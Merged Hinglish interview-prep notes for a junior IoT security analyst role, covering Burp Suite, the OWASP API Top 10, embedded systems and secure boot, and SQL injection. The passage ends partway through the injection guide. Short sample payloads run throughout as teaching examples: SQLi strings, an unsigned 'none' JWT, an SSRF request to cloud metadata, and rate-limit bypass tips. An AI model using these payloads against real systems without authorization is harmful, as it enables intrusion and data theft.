# Claude Master Notes

This file merges all source files inside the Claude folder.

## Contents

- [1. 01_BurpSuite_Complete_Guide.md](#1-01burpsuitecompleteguide-md)
- [2. 02_API_Security_Complete_Guide.md](#2-02apisecuritycompleteguide-md)
- [3. 03_IoT_Embedded_Systems_Guide.md](#3-03iotembeddedsystemsguide-md)
- [4. 04_Injections_Complete_Guide.md](#4-04injectionscompleteguide-md)
- [5. 05_Nmap_Complete_Guide.md](#5-05nmapcompleteguide-md)
- [6. 06_Networking_Wireshark_Guide.md](#6-06networkingwiresharkguide-md)
- [7. 07_Threading_CyberLaws_NetworkSecurity.md](#7-07threadingcyberlawsnetworksecurity-md)
- [8. 08_Resume_QA_Cryptography.md](#8-08resumeqacryptography-md)
- [9. 09_Quick_Reference_CheatSheet.md](#9-09quickreferencecheatsheet-md)

---

## 1. 01_BurpSuite_Complete_Guide.md

Source: 01_BurpSuite_Complete_Guide.md

# 🔴 01 — BURP SUITE: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📌 BURP SUITE KYA HOTA HAI?

Burp Suite ek **web application security testing tool** hai jo PortSwigger ne banaya hai. Ye ek **intercepting proxy** ki tarah kaam karta hai — matlab ye tere browser aur web server ke beech mein baith jaata hai aur sab traffic ko capture, inspect, modify kar sakta hai.

### Real-Life Example 🌍
Soch tera ek dost hai jo tere aur teacher ke beech message deliver karta hai — lekin wo message padh bhi sakta hai, badal bhi sakta hai, aur rokh bhi sakta hai. Burp Suite exactly wahi kaam karta hai browser aur server ke beech.

```
Browser  ──────►  Burp Suite (Middle Man)  ──────►  Web Server
         ◄──────                           ◄──────
```

### Main Purpose:
- Web application ki **vulnerabilities dhundhna**
- HTTP/HTTPS requests ko **inspect aur modify** karna
- **Security testing aur bug bounty hunting** karna
- OWASP Top 10 vulnerabilities test karna

---

## 🔐 SSL ENCRYPTED TRAFFIC KO BURP KAISE DEKH LETA HAI?

Ye bahut important question hai! Jab HTTPS hota hai toh traffic encrypted hoti hai — toh Burp kaise padh leta hai?

### Answer: SSL Interception (MITM Technique)

**Step-by-step process:**

1. **Burp ka apna CA Certificate hota hai** (Certificate Authority)
2. Jab tu Burp ka certificate apne browser mein **install karta hai**, browser ko lagta hai "Burp trusted hai"
3. Browser apni encrypted request **Burp ko bhejta hai**
4. Burp **decrypt karta hai** (kyunki browser ne usse trusted maana hai)
5. Burp phir **re-encrypt karke** real server ko bhejta hai
6. Server ka response aata hai → Burp **decrypt karke padhta hai** → phir browser ko bhejta hai

```
Browser → [Encrypt with Burp's cert] → Burp → [Decrypt] → [Read/Modify] → [Re-encrypt with Real cert] → Server
```

### Ye possible kyun hai?
Kyunki tujhe khud Burp ka certificate install karna padta hai — iska matlab ye **testing/authorized environment** mein hi kaam karta hai. Real attacker ke liye ye easy nahi hota (isliye isko authorized testing mein use karte hain).

> ⚠️ **Interview Tip:** Ye MITM (Man-In-The-Middle) attack ka controlled version hai — tujhe ye zaror bolna hai!

---

## 🧰 BURP SUITE KE MAIN COMPONENTS (Tab by Tab)

---

### 1. 🔀 PROXY — The Heart of Burp

**Kya hai?** Browser aur server ke beech interceptor.

**Kyu use karte hain?**
- Har HTTP request ko live pakadna
- Request ko modify karke dobara bhejna
- Parameters check karna

**Kaise use karte hain?**
1. Burp open karo → Proxy tab → Intercept ON karo
2. Browser mein proxy set karo: `127.0.0.1:8080`
3. Koi bhi website open karo — request Burp mein rok jaayegi
4. Modify karo → Forward karo

**Real Example:**
Login form mein username: `admin`, password: `1234` bheja — Burp ne pakad liya. Ab tujhe pata chal gaya ki kaunse parameters jaa rahe hain, aur tu unhe modify kar sakta hai.

---

### 2. 🎯 INTRUDER — Automated Attack Tool

**Kya hai?** Ye Burp ka automated fuzzing/brute-force tool hai.

**Kyu use karte hain?**
- Password brute force karna
- Parameter fuzzing karna
- Vulnerability automatically dhundhna

**Kaise use karte hain?**
1. Proxy mein request pakdo
2. Right-click → "Send to Intruder"
3. Attack position set karo (§ § se mark karo)
4. Payloads load karo
5. Attack start karo

---

#### 🔥 INTRUDER KE 4 ATTACK TYPES:

##### 1️⃣ Sniper Attack
- **Kya hai?** Ek time pe ek hi position mein payload inject karta hai
- **Kyu use karte hain?** Jab sirf ek field test karni ho
- **Real Example:** Password field mein ek-ek karke passwords try karna
  ```
  Request: username=admin&password=§PASSWORD§
  Payload list: [1234, password, admin123, ...]
  ```
- **Kitne requests?** 1 position × N payloads = N requests

##### 2️⃣ Battering Ram
- **Kya hai?** Sabhi marked positions mein **same payload** ek saath daalta hai
- **Kyu use karte hain?** Jab username aur password dono same test karne ho
- **Real Example:**
  ```
  Request: username=§ADMIN§&password=§ADMIN§
  Payload: admin → dono jagah "admin" jaata hai ek saath
  ```
- **Kitne requests?** N payloads = N requests

##### 3️⃣ Pitchfork Attack
- **Kya hai?** Multiple positions ke liye **alag-alag payload lists** use karta hai, parallel mein
- **Kyu use karte hain?** Jab tumhare paas known username:password pairs ho (credential stuffing)
- **Real Example:**
  ```
  Position 1 (username): [admin, user1, test]
  Position 2 (password): [admin123, pass1, test123]
  Round 1: admin:admin123
  Round 2: user1:pass1
  Round 3: test:test123
  ```
- **Kitne requests?** Shortest list ke barabar

##### 4️⃣ Cluster Bomb Attack
- **Kya hai?** Multiple positions ke liye **sabhi possible combinations** try karta hai
- **Kyu use karte hain?** Jab tumhe exact pairs nahi pata aur sabhi combinations try karne hain
- **Real Example:**
  ```
  Position 1 (username): [admin, user] — 2 payloads
  Position 2 (password): [1234, abcd, xyz] — 3 payloads
  Total combinations: 2×3 = 6 requests
  ```
- **Kitne requests?** List1 × List2 × ... (exponential growth)

> ⚠️ **Interview Gold:** "Sniper for single field, Battering Ram for same value multiple fields, Pitchfork for known pairs, Cluster Bomb for all combinations."

---

### 3. 🔁 REPEATER — Manual Request Modifier

**Kya hai?** Ek tool jahan tu manually request ko baar-baar modify karke bhej sakta hai.

**Kyu use karte hain?**
- Manually parameters change karke response dekhna
- Vulnerability confirm karna (jaise SQLi, XSS)
- Headers modify karna

**Real Example:**
```
GET /profile?id=1 → Response: Admin ka profile
GET /profile?id=2 → Response: User2 ka profile (IDOR vulnerability!)
```

---

### 4. 🕷️ SCANNER (Pro Only) — Automatic Vulnerability Scanner

**Kya hai?** Automatically website scan karta hai vulnerabilities ke liye.

**Kyu use karte hain?** Time bachata hai — automatically XSS, SQLi, etc. dhundh leta hai.

> Free version mein available nahi, lekin Community edition mein manual testing full hoti hai.

---

### 5. 🌐 SPIDER / CRAWLER

**Kya hai?** Website ke sabhi links, forms, aur parameters automatically map karta hai.

**Kyu use karte hain?** Attack surface pata karne ke liye — kitne pages hain, kya-kya endpoints hain.

---

### 6. 📊 DECODER

**Kya hai?** Encoding/Decoding tool.

**Kyu use karte hain?** Base64, URL encoding, HTML encoding, Hex — sab decode karna.

**Real Example:**
```
Encoded: YWRtaW4= → Decoded (Base64): admin
URL encoded: admin%40test.com → admin@test.com
```

---

### 7. 🔍 COMPARER

**Kya hai?** Do responses ko compare karta hai.

**Kyu use karte hain?** Blind SQLi ya username enumeration mein — response difference dekhna.

---

### 8. 📝 LOGGER (Burp Logger++)

**Kya hai?** Saari requests/responses ka log rakhta hai.

---

## 🎭 BURP SUITE KE FILTERS & SETTINGS

### Scope Setting:
- Sirf target website ki requests capture karo — baaki sab ignore
- Target → Scope mein URL add karo

### Match & Replace:
- Proxy → Options → Match & Replace
- Automatically har request mein kuch badal do (e.g., User-Agent spoof)

### Response Interception:
- By default sirf requests intercept hoti hain
- Responses bhi intercept kar sakte ho Options mein

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: Burp Suite kya hai aur iska main use kya hai?**
> A: Burp Suite ek web application penetration testing tool hai jo intercepting proxy ki tarah kaam karta hai. Iska main use HTTP/HTTPS traffic intercept karke web vulnerabilities test karna hai — jaise SQLi, XSS, IDOR, CSRF etc.

**Q2: Burp Suite HTTPS traffic kaise dekh sakta hai jab SSL encrypted hoti hai?**
> A: Burp apna khud ka CA certificate use karta hai. Jab hum uska certificate browser mein install karte hain, browser Burp ko trusted maanta hai aur encrypted traffic Burp ke paas jaati hai. Burp decrypt karke padhta hai — ye essentially a controlled MITM attack hai authorized testing ke liye.

**Q3: Intruder ke 4 attack types kya hain?**
> A: Sniper (ek position, multiple payloads), Battering Ram (multiple positions, same payload), Pitchfork (multiple positions, parallel alag lists), Cluster Bomb (multiple positions, sabhi combinations).

**Q4: Repeater aur Intruder mein difference kya hai?**
> A: Repeater manual hai — ek-ek request manually bhejte hain aur response dekhte hain. Intruder automated hai — wo automatically payloads inject karke multiple requests bhejta hai.

**Q5: Apne kaam mein Burp Suite kaise use kiya hai?**
> A: (Resume se) "Maine CyberHunter Club mein workshops conduct kiye jahan Burp Suite ka training diya. Network Security Internship mein 50+ endpoints pe security assessment kiya jahan Burp use kiya for web vulnerability testing."

**Q6: Burp Suite ke bina SSL pinning wala app test ho sakta hai?**
> A: Nahi directly — SSL pinning ko bypass karna padta hai (e.g., Frida tool se Android mein). SSL pinning ek extra security layer hai jo certificate ko hardcode kar deta hai app mein.

**Q7: Burp Suite ka Scope kyun important hai?**
> A: Scope set karne se sirf target application ki traffic capture hoti hai, baaki websites ki nahi. Ye ensure karta hai ki testing authorized domain tak hi limited rahe — ethical aur legal compliance ke liye zaroori hai.

---
*File 1 of 10 — Burp Suite Complete ✅*

---

## 2. 02_API_Security_Complete_Guide.md

Source: 02_API_Security_Complete_Guide.md

# 🟠 02 — API SECURITY: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📌 API KYA HOTA HAI?

**API = Application Programming Interface**

Real-life example se samjhte hain:

**Restaurant analogy 🍽️**
- Tu = Client (browser/app)
- Kitchen = Server (backend)
- Waiter = API

Tu seedha kitchen mein nahi jaata khana laane. Waiter (API) teri request leta hai, kitchen (server) tak jaata hai, aur wapas response laata hai.

```
Mobile App  ──── API Request (HTTP) ────►  Server/Database
            ◄─── API Response (JSON) ────
```

### Types of APIs:
| Type | Description | Example |
|------|-------------|---------|
| REST API | Most common, HTTP use karta hai | Twitter API, GitHub API |
| SOAP API | XML-based, older | Banking systems |
| GraphQL | Query language, flexible | Facebook, Shopify |
| WebSocket | Real-time, bidirectional | Chat apps, live scores |

---

## 🔗 REST API KI BASICS

### HTTP Methods (Verbs):
| Method | Kya karta hai | Real Example |
|--------|---------------|--------------|
| GET | Data laata hai | Profile dekhna |
| POST | Naya data create karta hai | Account banana |
| PUT | Poora data update karta hai | Puri profile badalna |
| PATCH | Partial update | Sirf phone number badalna |
| DELETE | Data delete karta hai | Account delete karna |

### API Response Codes:
| Code | Matlab | Example |
|------|--------|---------|
| 200 | OK - Success | Data mila |
| 201 | Created | Naya user bana |
| 400 | Bad Request | Galat data bheja |
| 401 | Unauthorized | Login nahi kiya |
| 403 | Forbidden | Permission nahi |
| 404 | Not Found | Endpoint nahi mila |
| 500 | Server Error | Server crash |

---

## 🧪 API TESTING KYA HOTI HAI?

API testing = Ye verify karna ki API sahi kaam kar rahi hai aur secure bhi hai.

**Two types:**

### 1. Functional Testing
- Kya API sahi response de rahi hai?
- Kya valid input pe correct output aa raha hai?

### 2. Security Testing (Hamara focus)
- Kya unauthorized access ho sakti hai?
- Kya data leak ho raha hai?
- Authentication bypass ho sakta hai?

---

## 🔴 OWASP API TOP 10 — Har Ek Vulnerability

### API1: Broken Object Level Authorization (BOLA/IDOR)
**Kya hai?** User doosre user ka data access kar sakta hai sirf ID badal ke.

**Real Example:**
```
GET /api/users/101/orders  → Meri orders dikhti hain ✅
GET /api/users/102/orders  → Doosre ka data bhi aa gaya ❌ (BOLA!)
```

**Fix:** Server side pe check karo — kya logged-in user ko is resource ka access hai?

---

### API2: Broken Authentication
**Kya hai?** Authentication mechanism weak hai — token steal ho sakta hai ya bypass ho sakta hai.

**Examples:**
- Weak JWT tokens
- No rate limiting on login → Brute force possible
- Token expiry nahi hai

**Real Example:**
```
JWT Token: eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4ifQ.
Algorithm: "none" → Signature verify hi nahi hoti!
```

---

### API3: Broken Object Property Level Authorization (BOPLA)
**Kya hai?** Mass assignment — user aise fields update kar sakta hai jo ushe nahi karni chahiye.

**Real Example:**
```json
PATCH /api/users/me
{"name": "Rishu", "role": "admin"}  ← Role change kar diya!
```

---

### API4: Unrestricted Resource Consumption
**Kya hai?** API mein rate limiting nahi hai — unlimited requests kar sakte hain (DoS possible).

**Example:** Password reset OTP ke liye unlimited SMS bhej sakte hain → Company ka paisa waste + DoS.

---

### API5: Broken Function Level Authorization
**Kya hai?** Admin-only functions normal user access kar sakta hai.

**Example:**
```
GET /api/admin/users → Normal user bhi yahan pahunch gaya!
DELETE /api/users/all → User ne sabka data delete kar diya!
```

---

### API6: Unrestricted Access to Sensitive Business Flows
**Kya hai?** Business logic bypass — jaise ek hi voucher baar-baar use karna.

**Example:** Discount coupon unlimited baar apply kar sakte hain kyunki API check nahi karti.

---

### API7: Server Side Request Forgery (SSRF)
**Kya hai?** Attacker server ko aise internal URLs fetch karwata hai jo bahar se accessible nahi hain.

**Example:**
```
POST /api/fetch-url
{"url": "http://169.254.169.254/latest/meta-data/"}  ← AWS internal metadata!
```

---

### API8: Security Misconfiguration
**Kya hai?** Default settings, unnecessary HTTP methods enabled, verbose error messages.

**Example:**
- CORS `*` allowed → Koi bhi domain API call kar sakta hai
- Stack trace error mein dikh raha hai → Information disclosure

---

### API9: Improper Inventory Management
**Kya hai?** Old/deprecated API versions still running hain jo insecure hain.

**Example:**
```
/api/v1/users  ← Old version, security patches nahi hain
/api/v3/users  ← Latest version, secure
```

---

### API10: Unsafe Consumption of APIs
**Kya hai?** Third-party APIs ko blindly trust karna bina validation ke.

---

## 🛠️ POSTMAN — API Testing Tool

**Kya hai?** Postman ek GUI tool hai jisse APIs ko manually test kiya jaata hai.

**Kyun use karte hain?**
- Easy interface mein API requests bhej sakte hain
- Response dekh sakte hain
- Authentication set kar sakte hain
- Collections bana sakte hain (organized testing)

### Postman Ki Main Features:

#### 1. Request Builder
```
Method: POST
URL: https://api.example.com/login
Headers: Content-Type: application/json
Body (raw JSON):
{
  "username": "admin",
  "password": "password123"
}
```

#### 2. Environment Variables
- Alag-alag environments ke liye (Dev, Staging, Production)
- Token ko variable mein store karo, baar-baar type mat karo

#### 3. Collections
- Related APIs ko group karo
- Sari endpoints organize rakho

#### 4. Tests (Automated Checks)
```javascript
// Response code check
pm.test("Status is 200", () => pm.response.to.have.status(200));
// Response body check
pm.test("Token exists", () => pm.expect(pm.response.json().token).to.exist);
```

#### 5. Authorization Types Supported:
- No Auth
- API Key
- Bearer Token (JWT)
- Basic Auth (username:password)
- OAuth 2.0

### Security Testing with Postman:
1. **IDOR Test:** Change user ID in URL
2. **Auth Bypass:** Remove token, send request
3. **Mass Assignment:** Add extra fields (role: admin)
4. **SQL Injection:** `' OR 1=1 --` in parameters
5. **Rate Limit Test:** Send 100 rapid requests

---

## 🔐 API AUTHENTICATION METHODS

### 1. API Key
```
GET /api/data
Headers: X-API-Key: abc123xyz
```
Simple hai, lekin agar key leak ho jaaye toh dangerous.

### 2. JWT (JSON Web Token)
```
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.signature
   Header (Base64)      Payload (Base64)         Signature
```
- Header: Algorithm type
- Payload: User info (claims) — visible to anyone!
- Signature: Verify karta hai ki token tamper nahi hua

**JWT Attacks:**
- Algorithm None Attack
- Weak Secret Brute Force
- Token Replay

### 3. OAuth 2.0
- Third-party login (Google, Facebook se login)
- Access token aur refresh token
- Scopes: limited permissions

---

## 🔒 API SECURITY BEST PRACTICES

1. **Always use HTTPS** — HTTP pe API nahi chalao
2. **Rate Limiting** — Ek IP se zyada requests block karo
3. **Input Validation** — Har input sanitize karo
4. **Authentication** — Strong tokens, short expiry
5. **Authorization** — Har request mein check karo
6. **Logging** — Saari API calls log karo
7. **Error Handling** — Stack trace mat dikhao users ko
8. **CORS** — Sirf trusted domains allow karo

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: API aur website mein kya fark hai?**
> A: Website human ke liye hoti hai (HTML, CSS with browser). API machine-to-machine communication ke liye hoti hai — data exchange JSON/XML format mein. APIs applications ke building blocks hain.

**Q2: REST aur SOAP mein difference?**
> A: REST lightweight, JSON use karta hai, HTTP verbs pe based. SOAP XML use karta hai, strict protocol, legacy systems mein use hota hai. REST modern preferred hai.

**Q3: BOLA/IDOR kya hai aur kaise test karte hain?**
> A: BOLA (Broken Object Level Authorization) — jab ek user doosre user ka data access kar sakta hai object ID badal ke. Test: Burp/Postman mein user ID badal ke request bhejo. Fix: Server-side authorization check.

**Q4: JWT token kaise verify hota hai?**
> A: JWT ke teen parts hote hain — Header, Payload, Signature. Server payload ko secret key se hash karta hai aur signature se compare karta hai. Agar match ho toh valid. Payload Base64 encoded hai — koi bhi decode kar sakta hai, isliye sensitive data mat daalo JWT mein.

**Q5: API security testing ke liye kaunse tools use karte ho?**
> A: Burp Suite (intercept & modify requests), Postman (manual API testing), OWASP ZAP (automated scanning), wfuzz/ffuf (fuzzing), jwt_tool (JWT testing).

**Q6: Rate limiting bypass kaise karte hain?**
> A: IP rotation (different IPs se requests), Header manipulation (X-Forwarded-For: different_ip), Slow request (rate limit window ke andar), distributed attack (multiple machines).

**Q7: Apne project mein API security kaise use ki?**
> A: (Resume se) "DICE project mein real-time intrusion detection implement kiya — API endpoints monitor karte the anomalous behavior ke liye. ChatPi Hub mein encrypted API communication implement ki for LAN chat server."

---
*File 2 of 10 — API Security Complete ✅*

---

## 3. 03_IoT_Embedded_Systems_Guide.md

Source: 03_IoT_Embedded_Systems_Guide.md

# 🟡 03 — IoT & EMBEDDED SYSTEMS: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📌 IC (INTEGRATED CIRCUIT) KYA HOTA HAI?

**IC = Integrated Circuit** — ye ek tiny chip hai jisme lakho ya karoroon electronic components (transistors, resistors, capacitors) ek hi semiconductor material (usually Silicon) pe print hote hain.

### Real-Life Example 🌍
Soch pehle ke zamane mein radio banane ke liye ek poori almari bhar ke components lagte the. Ab wahi sab kuch ek chotu si chip mein aa jaata hai — yahi IC hai!

### IC Kyun Zaroori Hai?
- **Size:** Bahut chota
- **Speed:** Bahut fast (GHz range)
- **Power:** Kam bijli khaata hai
- **Cost:** Mass production mein sasta

### IC Ke Types:
| Type | Full Form | Use |
|------|-----------|-----|
| MCU | Microcontroller Unit | IoT devices, embedded systems |
| CPU | Central Processing Unit | Computer processors |
| GPU | Graphics Processing Unit | Gaming, AI |
| FPGA | Field Programmable Gate Array | Custom hardware logic |
| ASIC | Application Specific IC | Cryptocurrency mining |

---

## 🧠 MCU (MICROCONTROLLER UNIT) — IoT Ka Brain

**Kya hai?** MCU ek single chip computer hai jisme CPU + RAM + Flash Memory + I/O Peripherals sab ek saath hote hain.

```
MCU Chip
├── CPU Core (Processing)
├── Flash Memory (Program store)
├── RAM (Temporary data)
├── GPIO Pins (Connect sensors)
├── UART/SPI/I2C (Communication)
└── ADC/DAC (Analog-Digital conversion)
```

### Popular MCUs in IoT:
| MCU | RAM | Flash | Clock | Use Case |
|-----|-----|-------|-------|----------|
| Arduino Uno (ATmega328P) | 2 KB | 32 KB | 16 MHz | Beginners, basic sensors |
| ESP8266 | 80 KB | 1 MB | 80 MHz | WiFi IoT projects |
| ESP32 | 520 KB | 4 MB | 240 MHz | WiFi+BT IoT, wearables |
| STM32F103 | 20 KB | 64 KB | 72 MHz | Industrial IoT |
| Raspberry Pi Pico (RP2040) | 264 KB | 2 MB | 133 MHz | Versatile embedded |
| nRF52840 | 256 KB | 1 MB | 64 MHz | Bluetooth LE wearables |

### Famous IoT Devices with Specs:
| Device | Processor | RAM | Storage | Use |
|--------|-----------|-----|---------|-----|
| Raspberry Pi 4 | ARM Cortex-A72, 1.8GHz | 1-8 GB | MicroSD (up to 64GB+) | Mini computer, security projects |
| Amazon Echo Dot | MediaTek MT8516 | 256 MB | 4 GB eMMC | Smart speaker, Alexa |
| Philips Hue Bridge | ARM7 | 64 MB | 16 MB Flash | Smart lights control |
| Smart Doorbell | ARM Cortex-M4 | 32 MB | 128 MB Flash | Video surveillance |
| Industrial PLC | Various | 64 KB–1 GB | 512 KB–8 GB | Factory automation |
| Fitbit Charge | ARM Cortex-M3 | 617 KB | 2.5 MB | Fitness tracking |

---

## 💾 MEMORY TYPES — Flash, ROM, RAM

### RAM (Random Access Memory)
- **Kya hai?** Temporary memory — power off hone pe sab kho jaata hai (Volatile)
- **Kyu use karte hain?** Program execution ke time variables store karna
- **MCU mein:** SRAM (Static RAM) use hoti hai — fast but expensive

**Real Example:** Tu calculator mein 5+3 karta hai — wo 8 RAM mein store hota hai. Calculator band karo → gone!

### Flash Memory
- **Kya hai?** Permanent memory — power off hone pe data rehta hai (Non-volatile)
- **Kyu use karte hain?** Program/firmware store karna
- **MCU mein:** Arduino ka code Flash mein store hota hai
- **Erase:** Block-by-block erase hoti hai, bit-by-bit nahi

**Real Example:** Phone ka storage Flash hai — band karo, data rehta hai.

### ROM (Read Only Memory)
- **Kya hai?** Factory mein program ki gayi permanent memory
- **Types:**
  - **ROM:** Completely fixed — change nahi ho sakti
  - **PROM:** Once programmable by user
  - **EPROM:** UV light se erase ho sakti hai
  - **EEPROM:** Electrically erase/reprogram ho sakti hai (byte-level)
  - **Flash:** EEPROM ka evolved version (block-level, cheaper, faster)

### Summary Table:
| Memory | Volatile? | Writable? | Speed | Use in IoT |
|--------|-----------|-----------|-------|------------|
| SRAM | Yes | Yes | Fast | Runtime data |
| DRAM | Yes | Yes | Slower | Large systems (RPi) |
| Flash | No | Yes (limited) | Medium | Firmware storage |
| EEPROM | No | Yes | Slow | Config/settings |
| ROM | No | No | Fast | Bootloader |

---

## 🔒 SECURE BOOT KYA HOTA HAI?

**Kya hai?** Secure Boot ek security mechanism hai jo ensure karta hai ki device startup pe **sirf trusted (verified) software** hi boot ho. Agar koi tampered ya unsigned firmware hai toh device boot hi nahi karega.

### Kaise Kaam Karta Hai? (Step-by-Step)

```
Power ON
   ↓
ROM Bootloader (Immutable — factory se aaya, change nahi ho sakta)
   ↓
Check Bootloader Signature (Public Key se verify)
   ↓
✅ Valid? → Load Next Stage Bootloader
❌ Invalid? → HALT! Boot nahi hoga
   ↓
Check OS/Firmware Signature
   ↓
✅ Valid? → Boot OS
❌ Invalid? → HALT!
```

### Signature Verify Kyun Hota Hai?

**Haan, Signature verify hoti hai** — aur ye bahut important hai!

**Kyun?**
1. **Integrity ensure karna** — firmware tamper nahi hua hai
2. **Authenticity** — manufacturer ka hi firmware hai, kisi attacker ka nahi
3. **Malware prevention** — rootkits, bootkits boot nahi ho sakte

**Kaise verify hoti hai?**
- Manufacturer ke paas ek **Private Key** hoti hai → firmware sign karta hai
- Device mein **Public Key** factory se embedded hoti hai (ROM mein)
- Boot time pe: Firmware ka hash nikalo → Public key se decrypt karo signature → Compare karo
- Match? ✅ Boot. No match? ❌ Stop.

```
Manufacturer: Firmware → Hash (SHA-256) → Encrypt with Private Key → Signature
Device Boot:  Signature → Decrypt with Public Key → Compare with Firmware Hash → Verify
```

### Agar Secure Boot NA Ho?
- Attacker phone/device roote kar sakta hai
- Custom malicious firmware flash kar sakta hai
- Device silently compromise ho sakta hai

---

## ⚡ FAST BOOT KYA HOTA HAI?

**Kya hai?** Fast Boot ek mode hai jisme bootloader minimal checks karke quickly OS load karta hai — full initialization skip hoti hai.

**Android mein Fastboot:**
- Ek low-level protocol hai
- Firmware flash karna, unlock karna, recovery mode — sab yahan se hota hai
- `fastboot flash boot boot.img` — kernel/boot image flash karo

**Fast Boot vs Secure Boot:**
| Feature | Fast Boot | Secure Boot |
|---------|-----------|-------------|
| Purpose | Quick startup | Security verification |
| Speed | Faster | Slightly slower |
| Checks | Minimal | Full signature verification |
| Security | Less | More |

**Security Concern:** Agar Secure Boot disabled hai aur Fastboot enabled hai → attacker device mein tampered firmware flash kar sakta hai!

---

## 🌐 IoT SECURITY — OWASP IoT TOP 10

### I1: Weak, Guessable, or Hardcoded Passwords
**Example:** Router ka default password `admin:admin` — kabhi change hi nahi kiya.

### I2: Insecure Network Services
**Example:** Telnet port open hai (plaintext communication).

### I3: Insecure Ecosystem Interfaces
**Example:** Web interface mein SQLi ya XSS vulnerability.

### I4: Lack of Secure Update Mechanism
**Example:** Firmware update HTTPS nahi use karta, signature verify nahi hoti.

### I5: Use of Insecure or Outdated Components
**Example:** Old SSL version, deprecated libraries.

### I6: Insufficient Privacy Protection
**Example:** Device personal data collect karta hai without encryption.

### I7: Insecure Data Transfer and Storage
**Example:** Sensor data HTTP pe transfer hoti hai.

### I8: Lack of Device Management
**Example:** Security patches automatically nahi aate.

### I9: Insecure Default Settings
**Example:** Debug ports enabled hain by default (UART, JTAG).

### I10: Lack of Physical Hardening
**Example:** UART pins exposed hain → attacker serial console access kar sakta hai.

---

## 🔍 IoT SECURITY TESTING — METHODS

### 1. Firmware Analysis (Ghidra use hota hai!)
```bash
# Firmware extract karna
binwalk -e firmware.bin

# Ghidra mein open karo for reverse engineering
# Check: Hardcoded credentials, debug symbols, encryption keys
```

### 2. Hardware Interface Testing
- **UART:** Serial console access — `/dev/ttyUSB0` se connect karo
- **JTAG:** Debug interface — memory dump, runtime control
- **SPI/I2C:** Flash chip se directly firmware dump karo

### 3. Network Traffic Analysis
- Wireshark se device ki traffic capture karo
- Check: Plaintext communication, weak encryption

### 4. Authentication Testing
- Default credentials try karo
- Brute force login

---

## ❓ EXPECTED INTERVIEW QUESTIONS WITH ANSWERS

**Q1: IC kya hai? MCU aur CPU mein kya fark hai?**
> A: IC (Integrated Circuit) ek semiconductor chip hai jisme multiple components integrated hote hain. CPU general-purpose processor hai — complex calculations ke liye. MCU (Microcontroller) all-in-one chip hai — CPU + RAM + Flash + Peripherals ek saath, IoT/embedded devices ke liye.

**Q2: Flash memory aur RAM mein kya fark hai?**
> A: RAM volatile hai — power off hone pe data jaata hai, fast hai, runtime mein use hoti hai. Flash non-volatile hai — power off pe data rehta hai, program/firmware store karta hai, slower hai RAM se.

**Q3: Secure Boot kya hai aur signature verify kyun hoti hai?**
> A: Secure Boot ensure karta hai ki boot ke time sirf manufacturer-verified firmware hi load ho. Signature isliye verify hoti hai kyunki ye prove karta hai ki firmware tamper nahi hua — manufacturer ki private key se sign hai, device ki embedded public key se verify hota hai. Agar koi attacker firmware modify kare toh signature match nahi karega aur device boot nahi hoga.

**Q4: IoT devices mein common vulnerabilities kya hain?**
> A: OWASP IoT Top 10 ke according — Hardcoded passwords, insecure network services (Telnet), lack of secure update mechanism, exposed debug interfaces (UART/JTAG), insecure data transfer (plaintext HTTP).

**Q5: ESP32 aur Raspberry Pi mein kya fark hai?**
> A: ESP32 ek MCU hai — 520KB RAM, 4MB Flash, 240MHz, low power, mainly sensors/actuators control ke liye. Raspberry Pi full single-board computer hai — 1-8GB RAM, SD card storage, Linux run karta hai, complex processing ke liye.

**Q6: Firmware reverse engineering kaise karte hain?**
> A: Pehle `binwalk` se firmware extract karo. Phir Ghidra mein load karo for disassembly. Check karo hardcoded credentials, cryptographic keys, debug ports. File system nikalo aur sensitive files dhundho.

**Q7: Apne PiGuard Pro project ke baare mein batao?**
> A: (Resume se) "Maine Raspberry Pi based network security dashboard banaya jo 20+ devices monitor karta tha real-time traffic filtering ke saath. Isme network anomaly detection implement ki thi aur monitoring efficiency 35% improve hui."

---
*File 3 of 10 — IoT & Embedded Systems Complete ✅*

---

## 4. 04_Injections_Complete_Guide.md

Source: 04_Injections_Complete_Guide.md

# 🔴 04 — INJECTIONS: Complete Interview Preparation Guide
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

## 📌 INJECTION KYA HOTA HAI?

**Injection** tab hota hai jab attacker **malicious data/code** kisi input field mein daal deta hai aur application us data ko **trusted command** ki tarah execute kar deta hai.

### Real-Life Analogy 🌍
Soch bank mein ek form hai — "Aapka naam likho." Tu likhe: `Rishu Kumar`. Bank wala padhe: OK.

Ab attacker likhe: `Rishu Kumar; DELETE ALL ACCOUNTS` — aur bank wala seedha execute kar de!

Ye injection hai — **data ki jagah code inject ho gaya**.

---

## 1️⃣ SQL INJECTION (SQLi)

### Kya Hai?
SQL database ko malicious SQL queries inject karke control karna.

### Kaise Kaam Karta Hai?

**Normal Query:**
```sql
SELECT * FROM users WHERE username='rishu' AND password='1234';
```

**Attack Input:**
```
Username: ' OR '1'='1
Password: anything
```

**Resulting Query:**
```sql
SELECT * FROM users WHERE username='' OR '1'='1' AND password='anything';
-- '1'='1' always true → ALL USERS RETURN → BYPASS!
```

### SQLi Ke Types:

#### A) In-Band SQLi (Response directly milta hai)
- **Error-Based:** Database error message mein data leak hota hai
  ```sql
  ' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()))) --
  ```
- **Union-Based:** UNION se extra data fetch karo
  ```sql
  ' UNION SELECT username, password FROM admin_users --
  ```

#### B) Blind SQLi (No direct response)
- **Boolean-Based:** True/False conditions se data guess karo
  ```sql
  ' AND 1=1 -- (page normal dikhe)
  ' AND 1=2 -- (page different dikhe → Blind SQLi confirmed!)
  ```
- **Time-Based:** Database ko sleep karwao, delay se confirm karo
  ```sql
  ' AND SLEEP(5) -- (5 second delay aaya → vulnerable!)
  ```

#### C) Out-of-Band SQLi
- DNS ya HTTP request se data bahar bhejo (advanced)

### SQLi Prevention:
1. **Prepared Statements / Parameterized Queries** ✅
   ```python
   cursor.execute("SELECT * FROM users WHERE username=?", (username,))
   ```
